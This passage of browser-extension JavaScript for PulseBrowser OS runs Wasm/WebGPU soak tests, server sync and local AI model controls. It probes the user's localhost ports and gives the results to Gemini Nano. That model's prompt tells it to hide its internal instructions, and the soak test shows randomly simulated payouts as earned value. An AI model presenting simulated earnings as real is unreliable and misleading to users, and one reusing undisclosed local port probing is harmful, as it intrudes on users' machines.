    if (isAllZeros || isUnchangedEcho) {
      throw new Error(
        isAllZeros
          ? "Proof buffer is all zeros (uninitialized Wasm memory)."
          : "Proof buffer is identical to input (no-op passthrough)."
      );
    }

    // Verify host input buffer remained isolated (not mutated in-place)
    const inputWasMutated = mock256Payload.some((b, idx) => b !== inputSnapshot[idx]);
    if (inputWasMutated) {
      throw new Error("Host input buffer was mutated in-place across Wasm boundary.");
    }

    // 5. Assign latency badge & update global flags
    let timecolor = "lightgreen";
    if (elapsedMs > 50) {
      timecolor = "red";
    } else if (elapsedMs > 25) {
      timecolor = "orange";
    } else if (elapsedMs > 10) {
      timecolor = "gold";
    }

    timeProof = `*[<font color="${timecolor}">${elapsedMs.toFixed(4)} ms</font>]`;
    WasmSuccess = true;

    if (!silent) {
      const engine = usedGPU ? "WebGPU" : "WASM";
      console.log(
        `[Success][${engine}] ${elapsedMs.toFixed(4)} ms | Proof (${proofBytes.length}B):`,
        outputProof
      );
    }

    return elapsedMs;
  } catch (testError) {
    console.error("[FAILED] Earner TEST Execution Pipeline broke:", testError);
    WasmSuccess = false;
    timeProof = `*[<font color="red">FAILED</font>]`;
    return -1;
  }
}

function currency(amount, displayCurrency = "$") {
  let raw = String(amount || "").replace(/BZ?\$|\$/g, "").trim();
  const num = Number(raw);
  const safe = isNaN(num) ? "0.00" : num.toFixed(4);

  let cur = String(displayCurrency || "$").trim().toUpperCase();
  cur = cur === "USD" || cur === "$" || cur === "US$" ? "$" : "BZ$";

  return `${cur}${safe}`;
}

let __PULSE_SUPABASE_SYNC_SUSPENDED__ = false;

async function CheckHostMessages(options = {}) {
  const force = Boolean(options?.force);
  if (!force && __PULSE_SUPABASE_SYNC_SUSPENDED__) return null;

  try {
    const storedIdentity = MyPulseIdentity || {};

    if (!storedIdentity.id) {
      console.warn("CheckHostMessages skipped: No identity ID found in MyPulseIdentity", storedIdentity);
      return null;
    }

    if (!force) return null;

    const response = await fetch("/.netlify/functions/PULSE-SERVER-SQL", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "x-pulse-mode": "sync"
      },
      body: JSON.stringify({
        action: "extsync",
        identity: storedIdentity,
        host: "PulseBrowser OS",
        online: typeof navigator !== "undefined" ? navigator.onLine : true,
        inactive: false
      })
    });

    const data = await response.json().catch(() => ({ ok: response.ok }));

    if (!response.ok && response.status !== 409 && !force) {
      __PULSE_SUPABASE_SYNC_SUSPENDED__ = true;
      console.error("Error Attempting To Sync Messages:", response.status, data.error || "");
      return { status: response.status, ...data };
    } else if (response.ok) {
      __PULSE_SUPABASE_SYNC_SUSPENDED__ = false;
    }

    if (data.ok === false) {
      console.error("Error Attempting To Sync Messages:", data.error || data);
      return { status: response.status, ...data };
    }

    // Only extract a string message (ignore boolean `true` when no message is queued)
    const incomingMessage = typeof data.message === "string"
      ? data.message
      : (typeof data.synced === "string" ? data.synced : null);

    if (incomingMessage && incomingMessage.trim() !== "") {
      HostHigherMessage = incomingMessage;
      appendCompanionMessage(CompanionDetailsMessage, "user", HostHigherMessage);
      HostHigherMessage = null;
    }

    return { status: response.status, ...data };
  } catch (err) {
    if (!force) __PULSE_SUPABASE_SYNC_SUSPENDED__ = true;
    console.error("Bigger Error Attempting To Sync Messages:", err);
    return { ok: false, error: err?.message || "Message sync failed" };
  }
}

async function pulseSupabaseSync() {
  if (__PULSE_SUPABASE_SYNC_SUSPENDED__) return;
  if (!MyPulseIdentity) return;
  let MyHost = "pulseworld.net";
  try {
    if (MyPulseIdentity.email) MyHost = MyPulseIdentity.email.split('@').pop();
    fetch("https://www.pulseworld.net/.netlify/functions/PULSE-SERVER-SQL", {
      method: "POST",
      headers: { "Content-Type": "application/json", "x-pulse-mode": "sync" },
      body: JSON.stringify({ action: "sync", host: "PulseBrowser OS", identity: MyPulseIdentity, lastPage: MyHost, online, inactive: false })
    }).then((response) => {
      if (!response.ok) __PULSE_SUPABASE_SYNC_SUSPENDED__ = true;
    }).catch(() => {
      __PULSE_SUPABASE_SYNC_SUSPENDED__ = true;
    });
  } catch {
    __PULSE_SUPABASE_SYNC_SUSPENDED__ = true;
  }
}

// Safe 24-Hour Soak Test Runner (Batched to avoid locking the browser/service worker)
async function start24HourSoakTest({ batchSize = 250, intervalMs = 250 } = {}) {
  if (soakTestTimer) {
    console.warn("[TEST] Soak test is already running.");
    return;
  }
  // Only cache GET requests
  if (!ServiceWorkerOnline) return;

  await pulseWasmCompute.initEngine();
  const endTime = Date.now() + (24 * 60 * 60 * 1000);
  let totalJobs = 0;
  let totalErrors = 0;
  let totalJobsString = Number(totalJobs);

  console.log(`[TEST] Starting 24h Soak Test (Batch: ${batchSize} jobs every ${intervalMs}ms)...`);

  let tickInterval = 0;
  let totalUnit = null;
  let totalUnits = 0;

  const tick = async () => {
    if (Date.now() >= endTime) {
      stopSoakTest();
      if (totalJobs >= 1000000000) {
        totalJobsString = (totalJobs/1000000000).toFixed(2) + " B";
      } else if (totalJobs >= 1000000) {
        totalJobsString = (totalJobs/1000000).toFixed(2) + " M";
      } else if (totalJobs >= 1000) {
        totalJobsString = (totalJobs/1000).toFixed(0) + " K";
      }
      if (totalErrors === 0) {
        totalUnit = "Val: ";
        totalUnits = currency(assumedValue);
      } else {
        totalUnit = "Err: ";
        totalUnits = totalErrors;
      }
      console.log("WASM Daily Total Value: " + currency(assumedValue));
      CompanionMessage = `WASM Daily Batches Succeeded.. [<font color="lightgreen">Complete</font>] (Jobs: ${totalJobsString} | ${totalUnit}${totalUnits})`;
      setTimeout(() => {
        CompanionMessage = "Waiting for PulseEarner Job Submissions...";
      }, 4000);      
      console.log(`[TEST] 24-Hour Soak Test Complete! Total Jobs: ${totalJobs}, ${totalUnit}${totalUnits}`);
      return;
    }

    const batchStart = performance.now();
    for (let i = 0; i < batchSize; i++) {
      const res = await runEngineTest(true);
      if (res < 0) totalErrors++;
      else totalJobs++;
    }
    const batchMs = performance.now() - batchStart;

    // Log status every 25,000 jobs so DevTools doesn't crash from log spam
    if (totalJobs % 25000 === 0) {
      tickInterval++;
      // Only cache GET requests
      if (!ServiceWorkerOnline) stopSoakTest();
      // Models realistic DePIN compute payouts (e.g., Golem tasks / Fluence compute units)
      // 80% lightweight micro-tasks ($0.0005 - $0.0020)
      // 15% standard compute jobs ($0.0020 - $0.0060)
      // 5% heavy AI/rendering workloads ($0.0060 - $0.0150)

      const roll = Math.random();
      let jobReward;

      // if (roll < 0.80) {
      //   jobReward = 0.0005 + Math.random() * 0.0015;
      // } else if (roll < 0.95) {
      //   jobReward = 0.0020 + Math.random() * 0.0040;
      // } else {
      //   jobReward = 0.0060 + Math.random() * 0.0090;
      // }
      // Realistic browser WebGPU worker payout model (USD / USDC equivalent)
      // Based on Compute Network ($0.63 - $0.72 per 1M tokens) & Neurolov micro-batches

      const ratePerToken = (0.63 + Math.random() * 0.09) / 1_000_000; // $0.63 - $0.72 per 1M tokens
      let tokensProcessed = 0;

      if (roll < 0.80) {
        // 80%: Short chat completions / micro-inference (100 to 600 tokens)
        tokensProcessed = 100 + Math.random() * 500;
      } else if (roll < 0.95) {
        // 15%: Medium context inference / small image steps (600 to 2,500 tokens)
        tokensProcessed = 600 + Math.random() * 1900;
      } else {
        // 5%: Heavy batch / Neurolov swarm simulation replay (2,500 to 6,000 tokens)
        tokensProcessed = 2500 + Math.random() * 3500;
      }

      jobReward = tokensProcessed * ratePerToken;

      assumedValue += jobReward;

      console.log("WASM Daily Assumed Value: " + currency(assumedValue));
      if (totalJobs >= 1000000000) {
        totalJobsString = (totalJobs/1000000000).toFixed(2) + " B";
      } else if (totalJobs >= 1000000) {
        totalJobsString = (totalJobs/1000000).toFixed(2) + " M";
      } else if (totalJobs >= 1000) {
        totalJobsString = (totalJobs/1000).toFixed(0) + " K";
      }
      if (totalErrors === 0) {
        totalUnit = "Val: ";
        totalUnits = currency(jobReward);
      } else {
        totalUnit = "Err: ";
        totalUnits = totalErrors;
      }
      const avgJobMs = (batchMs / batchSize).toFixed(4);
      let avgJobColor = "lightgreen";
      if (avgJobMs >= 0.01) {
        avgJobColor = "red";
      } else if (avgJobMs >= 0.005) {
        avgJobColor = "orange";
      }
      const nowAllTime = new Date().toLocaleTimeString("en-US", {
        hour: "numeric",
        minute: "2-digit",
        second: "2-digit",
        hour12: true
      });
      CompanionMessage = `WASM Batch ${nowAllTime}.. [<font color=${avgJobColor}>Avg: ${avgJobMs} ms</font>] (Jobs: ${totalJobsString} | ${totalUnit}${totalUnits})`;
      console.log(`[SOAK STATUS] Jobs: ${totalJobs.toLocaleString()} | Avg/Job: ${avgJobMs} ms | ${totalUnit}${totalUnits}`);
    }

    soakTestTimer = setTimeout(tick, intervalMs);
  };

  tick();
}

function stopSoakTest() {
  if (soakTestTimer) {
    clearTimeout(soakTestTimer);
    soakTestTimer = null;
    pulseWasmCompute.shutdown();
  }
}

function makeBuffered(fn) {
  return (...args) => {
      if (ErrorCount >= MAX_ERRORS) {
          if (!ErrorOverflow) {
              ErrorOverflow = true;
              fn("⚠ Error buffer overflow — further errors suppressed");
          }
          return;
      }
      ErrorCount++;
      fn(...args);
  };
}
function safeSpeak(msg) {
  if (errorLock) return;
  errorLock = true;
  try {
    console.error("[Global Error Caught] ", msg);
  } catch (e) {
    console.warn("pulsepalSpeak failed:", e);
  }
  errorLock = false;
}

async function runLocalAI() {
  if (RunningAI) return; // already running
  if (typeof LanguageModel === 'undefined') {
    console.error("Pulse Pal (Gemini Nano) is not supported in this browser version.");
    return;
  }
  RunningAI = true;

  const status = await LanguageModel.availability();

  if (status === 'unavailable') {
    console.info("Pulse Pal (Gemini Nano) cannot run on this device hardware (status: unavailable).");
    RunningAI = false;
    return;
  }

  try {
    if (!aiSession) {
      // 1. Initialize the session using the modern nested outputs architecture
      const ok = await initializeExoskeleton();
      if (!ok || !aiSession) {
        RunningAI = false;
        return;
      }
      ActiveWebSockets = await testLocalWebSockets();
      ActiveWebSocketsReadable = JSON.stringify(ActiveWebSockets, null, 2);
    }
    const securityPrompt = `You are Overmind AI Active Security on PulseWorld.net. Review the user's local port scan below and explain it clearly in under 900 characters using plain text only (NO markdown asterisks like **).

    Rules:
    1. ONLY warn about ports that are actively OPEN / IN USE (such as proxies 8118, 8888, 9050 or active screen-sharing like AnyDesk 6568/7070, TeamViewer 5938, RDP 3389, VNC 5900). Warn the user to close unknown watchers before logging into their identity vault.
    2. Treat "connection_refused", "timeout", or "free" ports as SAFE and CLOSED. Summarize closed remote-access tools in one short reassuring sentence—never mark closed ports as critical or warnings.
    3. Do NOT mention character limits or internal prompt instructions in your reply.

    Port Scan Data:
    ` + ActiveWebSocketsReadable;

    // // 2. Wrap the prompt to strictly enforce identity and character limits at execution time
    // let rawPrompt = `You are Overmind AI specifically setup for Active Security! Please go over the User's active websockets and explain them to the user in 950 CHARACTERS or less, we are currently in (www.PulseWorld.net) and we help secure their environments by checking open sockets: ` + ActiveWebSocketsReadable;
    
    // 3. Fire the wrapped prompt
    const response = await aiSession.prompt(securityPrompt);
    // if (aiLogBox) aiLogBox.appendChild(response);
    ActiveWebSocketsAIResponse = response;
    console.log("AI Security Pulse Pal: " + response);

    // Connect Security Nano (WebSocket Scanner) into the Shared AI Context Bus & Snapshot Store
    try {
      const socketArr = Array.isArray(ActiveWebSockets)
        ? ActiveWebSockets
        : (ActiveWebSockets && typeof ActiveWebSockets === "object"
          ? Object.entries(ActiveWebSockets).map(([port, info]) => ({ port, ...(typeof info === "object" && info ? info : { status: String(info) }) }))
          : []);
      const openCount = socketArr.filter((s) => s && /open|in_use|listening/i.test(String(s.status || s.state || ""))).length;
      safeStorageSet({
        pulseSecurityScanSnapshot_v1: {
          ts: Date.now(),
          openCount,
          sockets: socketArr,
          aiSummary: String(response || "").trim(),
        },
      });
      await sharedAIContextInitPromise;
      appendSharedAIContext({
        source: "nano-security",
        modelLabel: "Security Nano (WebSocket Scanner)",
        userText: "Active WebSocket & Local Port Security Scan",
        assistantText: String(response || "").trim(),
        meta: { openCount },
      });
    } catch (_) {}
    RunningAI = false;

  } catch (error) {
    console.error("Failed to initialize Pulse Pal (Gemini Nano) session:", error);
    RunningAI = false;
  }
}

setTimeout(runLocalAI, 50);
setTimeout(initWebGPUCompute, 50);

// In a Service Worker or Background Script
self.addEventListener('error', (event) => {
  safeSpeak(event.error);
});
chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (!msg || !msg.type || msg.target === "pb-offscreen-ai") return;

  switch (msg.type) {
    case "PB_HIGHER_PROGRESS": {
      // Keep SW fallback state fresh when Offscreen AI host emits progress/replies
      if (msg.stage === "disabled") {
        higherEngineLoading = false;
        higherEngineReady = false;
        higherLastProgress = null;
        return;
      }

      // Ignore stale loading/ready ticks if user already turned Higher AI off
      if (higherUserDisabled || !higherEnabled) return;

      higherLastProgress = msg;
      if (msg.stage === "ready") {
        higherEngineReady = true;
        higherEngineLoading = false;
        higherEngineError = null;
      } else if (msg.stage === "error") {
        higherEngineLoading = false;
        higherEngineReady = false;
        higherEngineError = msg.text || "AI failed to load";
      } else if (msg.stage === "loading") {
        higherEngineLoading = true;
      }
      return;
    }

    case "STAY_AWAKE": {
      self.pulseDeviceActive = true;
      if (typeof chrome !== "undefined" && chrome.power) {
        chrome.power.releaseKeepAwake();
      }
      return;
    }

    case "PB_HIGHER_STREAM": {
      return;
    }

    case "PB_HIGHER_REPLY": {
      HigherIntellect = msg.text || HigherIntellect;
      HigherIntellectId = msg.id ?? HigherIntellectId;
      HigherIntellectPrompt = msg.prompt || HigherIntellectPrompt;

      safeStorageSet({
        higherLastReply: {
          id: msg.id,
          prompt: msg.prompt || null,
          text: msg.text,
          modelKey: msg.modelKey || higherActiveModelKey || null,
          modelLabel:
            msg.modelLabel ||
            (higherActiveModelKey && HIGHER_MODELS[higherActiveModelKey]?.label) ||
            null,
          error: Boolean(msg.error),
          ts: msg.ts || Date.now(),
        },
        higherPendingRequest: null,
      });

      if (msg.prompt && !msg.error && msg.text) {
        sharedAIContextInitPromise.then(() => {
          appendSharedAIContext({
            source: "higher",
            modelLabel: msg.modelLabel || msg.modelKey || higherActiveModelKey || "Higher AI",
            userText: msg.prompt,
            assistantText: msg.text,
          });
        });
      }
      return;
    }

    case "PB_HIGHER_AGENT_RESULT": {
      if (msg.text) {
        sharedAIContextInitPromise.then(() => {
          appendSharedAIContext({
            source: "deepagent",
            modelLabel: msg.modelKey || "DeepAgent Swarm",
            userText: msg.prompt || "DeepAgent Swarm Task",
            assistantText: msg.text,
            meta: {
              threadId: msg.threadId,
              fileKeys: Array.isArray(msg.fileKeys) ? msg.fileKeys : [],
              taskCount: msg.taskCount || 0,
            },
          });
        });
      }
      return;
    }

    case "PULSE_OS_NOTIFY": {
      console.log(
        "%c[PULSEWORLD CONTENT] Kernel Notification:",
        "color:#00C8FF; font-family:monospace;",
        msg.text
      );
      return;
    }

    case "HISTORY_BACK": {
      if (msg.url) {
        comeback = true;
        comebackURL = msg.url;
        pbPreconnect([msg.url]);
        fetch(msg.url, { mode: "no-cors" }).catch(() => {});
        setTimeout(backToOriginal, 200);
        sendResponse({ ok: true });
      }
      return;
    }

    case "PB_GATHER_ORDERS": {
      const promptText = msg.LowerIntellect || msg.MyLowerIntellect;
      let requestId = null;
      if (promptText) {
        MyLowerIntellect = promptText;
        requestId = msg.requestId || (++higherReqCounter);
        callHigherAI(MyLowerIntellect, requestId); // async: streamed + pushed via PB_HIGHER_REPLY
        MyLowerIntellect = null;
      }
      if (msg.aiSettingsSize) {
        aiSettingsSize = msg.aiSettingsSize;
      } 
      if (msg.aiPopupSize) {
        aiPopupSize = msg.aiPopupSize;
      }
      if (msg.PulseNeurolovNode) {
        PulseNeurolovNode = msg.PulseNeurolovNode;
      }
      if (msg.PulseNeurolovPts) {
        PulseNeurolovPts = msg.PulseNeurolovPts;
      }
      if (msg.PulseNeurolovDiff) {
        PulseNeurolovDiff = msg.PulseNeurolovDiff;
      }
      sendResponse({ ok: true, OvermindOrders, HigherIntellect, HigherIntellectId, HigherIntellectPrompt, requestId, PulseNeurolovNode, PulseNeurolovPts, PulseNeurolovDiff });
      HigherIntellect = null; // hand a reply over only once
      HigherIntellectId = null;
      HigherIntellectPrompt = null;
      OvermindOrders = null;
      PulseNeurolovDiff = 0;
      break;
    }

    case "PB_COMPANION_PAUSE":
      ServiceWorkerOnline = false;
      safeStorageSet({ ServiceWorkerOnline });
      sendResponse({ ok: true, ServiceWorkerOnline });
      break;

    // ---- Phase 2: On-Demand AI Enable / Status / Model Switch ----

    case "PB_HIGHER_SELECT_MODEL": {
      const pickedKey = msg.modelKey;
      if (!pickedKey || !isKnownHigherKey(pickedKey)) {
        sendResponse({ ok: false, error: "Unknown model: " + pickedKey });
        break;
      }
      enqueueHigherControl(async () => {
        await higherInitStoragePromise;
        // Always remember user's hand-picked model choice persistently (WebLLM OR Transformers.js!)
        higherActiveModelKey = pickedKey;
        higherUserChosen = true;
        await persistHigherState({ higherActiveModelKey: pickedKey, higherUserChosen: true });
        if (await hasLiveHigherOffscreen()) {
          await sendToOffscreenAI("select", {
            modelKey: pickedKey,
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
        }
        sendResponse({ ok: true, modelKey: higherActiveModelKey, userChosen: true });
      });
      return true;
    }

    case "PB_HIGHER_ENABLE": {
      enqueueHigherControl(async () => {
        try {
          await higherInitStoragePromise;
          // Always honor explicit choice first, then saved hand-picked model (WebLLM OR Transformers.js!)
          const requestedKey = isKnownHigherKey(msg.modelKey)
            ? msg.modelKey
            : (isKnownHigherKey(higherActiveModelKey) ? higherActiveModelKey : null);

          higherEnabled = true;
          higherUserDisabled = false;
          if (requestedKey) {
            higherActiveModelKey = requestedKey;
            higherUserChosen = true;
          }
          await persistHigherState({
            higherEnabled: true,
            higherUserDisabled: false,
            ...(requestedKey ? { higherActiveModelKey: requestedKey, higherUserChosen: true } : {}),
          });

          if (canUseHigherOffscreen()) {
            const offRes = await sendToOffscreenAI("enable", {
              modelKey: requestedKey,
              hydrateState: {
                enabled: true,
                userDisabled: false,
                modelKey: requestedKey,
                force: true,
              },
            });
            if (offRes && offRes.ok) {
              higherGpuInfo = offRes.gpuInfo || higherGpuInfo;
              if (!higherUserDisabled && offRes.modelKey && isKnownHigherKey(offRes.modelKey)) {
                higherActiveModelKey = offRes.modelKey;
                higherUserChosen = true;
                await persistHigherState({
                  higherEnabled: true,
                  higherUserDisabled: false,
                  higherActiveModelKey: offRes.modelKey,
                  higherUserChosen: true,
                });
              }
              sendResponse({ ...offRes, userChosen: higherUserChosen });
              return;
            }
            // Offscreen IS supported — never spin up a second duplicate SW engine!
            sendResponse(offRes || { ok: false, error: "Offscreen AI host failed to enable model" });
            return;
          }

          const gpuInfo = await detectGPUCapacity(true);
          const modelKey = pickModelForGPU(gpuInfo, requestedKey);
          const changedModel = higherActiveModelKey && higherActiveModelKey !== modelKey;
          if (changedModel) {
            higherEngineEpoch++;
            await unloadSWEngine();
            higherLastProgress = null;
            higherEngineError = null;
          }
          higherActiveModelKey = modelKey;
          higherUserChosen = true;
          await persistHigherState({ higherEnabled: true, higherUserDisabled: false, higherActiveModelKey: modelKey, higherUserChosen: true });
          const entry = HIGHER_MODELS[modelKey];
          console.log(`🧠 AI enabled — GPU: ${gpuInfo.vramMB || "?"}MB — Model: ${entry.label}`);
          getHigherEngine().catch((err) => console.error("🧠 Pre-load failed:", err));
          sendResponse({
            ok: true,
            gpuInfo,
            modelKey,
            modelLabel: entry.label,
            userChosen: higherUserChosen,
            ready: higherEngineReady,
            loading: higherEngineLoading,
            lastProgress: higherLastProgress,
          });
        } catch (err) {
          sendResponse({ ok: false, error: err.message || String(err) });
        }
      });
      return true;
    }

    case "PB_HIGHER_STATUS": {
      (async () => {
        await higherInitStoragePromise;
        // Wait briefly (max 150ms) for any quick transition without ever stalling behind a slow download
        await Promise.race([
          higherControlQueue.catch(() => {}),
          new Promise((r) => setTimeout(r, 150)),
        ]);

        const offscreenAlive = await hasLiveHigherOffscreen();
        const shouldQueryOffscreen = canUseHigherOffscreen() && (offscreenAlive || (higherEnabled && !higherUserDisabled));

        if (shouldQueryOffscreen) {
          const offRes = await sendToOffscreenAI("status", {
            autoResume: (!higherUserDisabled && higherEnabled) ? Boolean(msg.autoResume) : false,
            refreshGpu: Boolean(msg.refreshGpu),
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
              force: higherUserDisabled || higherUserChosen,
            },
          });
          if (offRes && offRes.ok) {
            higherGpuInfo = offRes.gpuInfo || higherGpuInfo;
            // Authoritative Off-state protection: stale offscreen response can NEVER undo userDisabled=true!
            if (higherUserDisabled) {
              const preferredKey = isKnownHigherKey(higherActiveModelKey)
                ? higherActiveModelKey
                : offRes.modelKey;
              const preferredLabel = getHigherLabelByKey(preferredKey) || offRes.modelLabel;
              sendResponse({
                ...offRes,
                enabled: false,
                userDisabled: true,
                userChosen: higherUserChosen,
                ready: false,
                loading: false,
                modelKey: preferredKey,
                modelLabel: preferredLabel,
              });
              return;
            }
            // Authoritative user-choice lock: never let recommendedKey overwrite user's locked model pick!
            if (higherUserChosen && isKnownHigherKey(higherActiveModelKey)) {
              sendResponse({
                ...offRes,
                userChosen: true,
                modelKey: higherActiveModelKey,
                modelLabel: getHigherLabelByKey(higherActiveModelKey) || offRes.modelLabel,
              });
              return;
            }
            if (offRes.enabled && offRes.modelKey && isKnownHigherKey(offRes.modelKey)) {
              higherActiveModelKey = offRes.modelKey;
            } else if (!higherActiveModelKey && offRes.modelKey && isKnownHigherKey(offRes.modelKey)) {
              higherActiveModelKey = offRes.modelKey;
            }
            sendResponse({ ...offRes, userChosen: higherUserChosen });
            return;
          }
        }

        // Fast zero-overhead status path when Higher AI is Off (does not even spawn Offscreen/Worker!)
        const gpuInfo = await detectGPUCapacity(Boolean(msg.refreshGpu));
        const recommendedKey = pickModelForGPU(gpuInfo, null);
        const recommendedEntry = HIGHER_MODELS[recommendedKey] || HIGHER_MODELS[HIGHER_DEFAULT_KEY];
        const modelKey = isKnownHigherKey(higherActiveModelKey)
          ? higherActiveModelKey
          : recommendedKey;
        const modelLabel = getHigherLabelByKey(modelKey) || recommendedEntry.label;

        if (!canUseHigherOffscreen() && msg.autoResume && higherEnabled && !higherUserDisabled && !higherEnginePromise && !higherEngineLoading && HIGHER_MODELS[modelKey]) {
          higherActiveModelKey = modelKey;
          getHigherEngine().catch((err) => console.error("🧠 Auto-resume failed:", err));
        }

        sendResponse({
          ok: true,
          enabled: higherUserDisabled ? false : higherEnabled,
          userDisabled: higherUserDisabled,
          userChosen: higherUserChosen,
          engine: isTransformersModelKey(modelKey) ? "transformers" : "webllm",
          ready: higherUserDisabled ? false : higherEngineReady,
          loading: higherUserDisabled ? false : higherEngineLoading,
          error: higherUserDisabled ? null : higherEngineError,
          lastProgress: higherUserDisabled ? null : higherLastProgress,
          modelKey,
          modelLabel,
          recommendedKey,
          recommendedLabel: recommendedEntry.label,
          gpuInfo,
          models: serializeModelsList(gpuInfo),
        });
      })();
      return true;
    }

    case "PB_HIGHER_SWITCH_MODEL": {
      const newKey = msg.modelKey;
      if (!newKey || !isKnownHigherKey(newKey)) {
        sendResponse({ ok: false, error: "Unknown model: " + newKey });
        break;
      }
      enqueueHigherControl(async () => {
        await higherInitStoragePromise;
        // Persist user's explicit switch IMMEDIATELY before awaiting offscreen so no race can overturn it
        higherActiveModelKey = newKey;
        higherUserChosen = true;
        higherEnabled = true;
        higherUserDisabled = false;
        await persistHigherState({ higherEnabled: true, higherUserDisabled: false, higherActiveModelKey: newKey, higherUserChosen: true });

        if (canUseHigherOffscreen()) {
          const offRes = await sendToOffscreenAI("switch", {
            modelKey: newKey,
            hydrateState: {
              enabled: true,
              userDisabled: false,
              modelKey: newKey,
              force: true,
            },
          });
          if (offRes && offRes.ok) {
            sendResponse(offRes);
            return;
          }
          // Offscreen IS supported — never spawn a duplicate CreateMLCEngine in the Service Worker!
          sendResponse(offRes || { ok: false, error: "Offscreen AI host failed to switch model" });
          return;
        }

        higherEngineEpoch++;
        await unloadSWEngine();
        higherEngineError = null;
        higherLastProgress = null;
        const entry = HIGHER_MODELS[newKey];
        console.log(`🧠 Switching model to ${entry.label}`);
        getHigherEngine().catch((err) => console.error("🧠 Switch pre-load failed:", err));
        sendResponse({ ok: true, modelKey: newKey, modelLabel: entry.label });
      });
      return true;
    }

    case "PB_HIGHER_DISABLE":
      (async () => {
        await higherInitStoragePromise;
        // HARD PREEMPTIVE DISABLE: Never wait behind higherControlQueue (which could be waiting on a download)!
        higherEngineEpoch++;
        higherEnabled = false;
        higherUserDisabled = true;
        higherEngineReady = false;
        higherEngineLoading = false;
        higherEngineError = null;
        higherLastProgress = null;
        await persistHigherState({ higherEnabled: false, higherUserDisabled: true, higherPendingRequest: null });

        if (await hasLiveHigherOffscreen()) {
          await sendToOffscreenAI("disable", {
            hydrateState: {
              enabled: false,
              userDisabled: true,
              modelKey: higherActiveModelKey,
              force: true,
            },
          });
        }
        await unloadSWEngine();
        broadcastHigherProgress({
          stage: "disabled",
          modelKey: higherActiveModelKey,
          modelLabel: higherActiveModelKey && HIGHER_MODELS[higherActiveModelKey] ? HIGHER_MODELS[higherActiveModelKey].label : null,
          progress: 0,
          text: "AI disabled by user.",
        });
        console.log("🧠 AI disabled by user");
        sendResponse({ ok: true, enabled: false, userDisabled: true, modelKey: higherActiveModelKey });
      })();
      return true;

    case "PB_GET_SECURITY_SCAN": {
      (async () => {
        try {
          if (!ActiveWebSockets && typeof testLocalWebSockets === "function") {
            ActiveWebSockets = await testLocalWebSockets();
            ActiveWebSocketsReadable = JSON.stringify(ActiveWebSockets, null, 2);
          }
          const socketArr = Array.isArray(ActiveWebSockets)
            ? ActiveWebSockets
            : (ActiveWebSockets && typeof ActiveWebSockets === "object"
              ? Object.entries(ActiveWebSockets).map(([port, info]) => ({ port, ...(typeof info === "object" && info ? info : { status: String(info) }) }))
              : []);
          const openPorts = socketArr.filter((s) => s && /open|in_use|listening/i.test(String(s.status || s.state || "")));
          sendResponse({
            ok: true,
            sockets: socketArr,
            openCount: openPorts.length,
            aiSummary: ActiveWebSocketsAIResponse || "",
            ts: Date.now(),
          });
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_CACHED_MODELS": {
      (async () => {
        try {
          const res = await sendToOffscreenAI("cached_models", {});
          sendResponse(res || { ok: false, cachedModels: [] });
        } catch (err) {
          sendResponse({ ok: false, cachedModels: [], error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_TRANSFORMERS_STATUS": {
      (async () => {
        try {
          const res = await sendToOffscreenAI("transformers_status", {});
          sendResponse(res || { ok: false });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_ANALYZE_IMAGE_WEBNN": {
      (async () => {
        try {
          const res = await sendToOffscreenAI("analyze_image_webnn", {
            imageDataUrl: msg.imageDataUrl || "",
          });
          sendResponse(res || { ok: false });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_MELLOWTEL_STATUS": {
      (async () => {
        try {
          const res = await sendToOffscreenAI("mellowtel_status", {});
          sendResponse(res || { ok: false });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_ROSTER": {
      (async () => {
        try {
          await higherInitStoragePromise;
          await sharedAIContextInitPromise;
          const offRes = await sendToOffscreenAI("roster", {
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
          const recentBySource = {};
          for (const e of sharedAIContextEntries) {
            if (e && e.source) {
              recentBySource[e.source] = {
                ts: e.ts || 0,
                preview: String(e.assistantText || "").slice(0, 110),
              };
            }
          }
          const socketArr = Array.isArray(ActiveWebSockets)
            ? ActiveWebSockets
            : (ActiveWebSockets && typeof ActiveWebSockets === "object"
              ? Object.entries(ActiveWebSockets).map(([port, info]) => ({ port, ...(typeof info === "object" && info ? info : { status: String(info) }) }))
              : []);
          sendResponse({
            ...(offRes || { ok: true }),
            securityScan: {
              scanned: socketArr.length > 0,
              openCount: socketArr.filter((s) => s && /open|in_use|listening/i.test(String(s.status || s.state || ""))).length,
              aiSummary: ActiveWebSocketsAIResponse || "",
            },
            recentBySource,
            busCount: sharedAIContextEntries.length,
          });
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_CONCERT": {
      (async () => {
        try {
          await higherInitStoragePromise;
          await sharedAIContextInitPromise;
          if (!ActiveWebSockets && typeof testLocalWebSockets === "function") {
            try {
              ActiveWebSockets = await testLocalWebSockets();
              ActiveWebSocketsReadable = JSON.stringify(ActiveWebSockets, null, 2);
            } catch (_) {}
          }
          const offRes = await sendToOffscreenAI("concert", {
            prompt: msg.prompt || "",
            targetFile: msg.targetFile || "/swarm_report.md",
            modelKey: msg.modelKey || null,
            realmSummary: typeof msg.realmSummary === "string"
              ? msg.realmSummary.slice(0, 1800)
              : (typeof realmSummary === "string" ? realmSummary.slice(0, 1800) : ""),
            realmIntelligence: Array.isArray(msg.realmIntelligence)
              ? msg.realmIntelligence
              : (Array.isArray(realmIntelligence) ? realmIntelligence.slice(0, 30) : []),
            securityData: {
              sockets: ActiveWebSockets || [],
              aiSummary: ActiveWebSocketsAIResponse || "",
            },
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
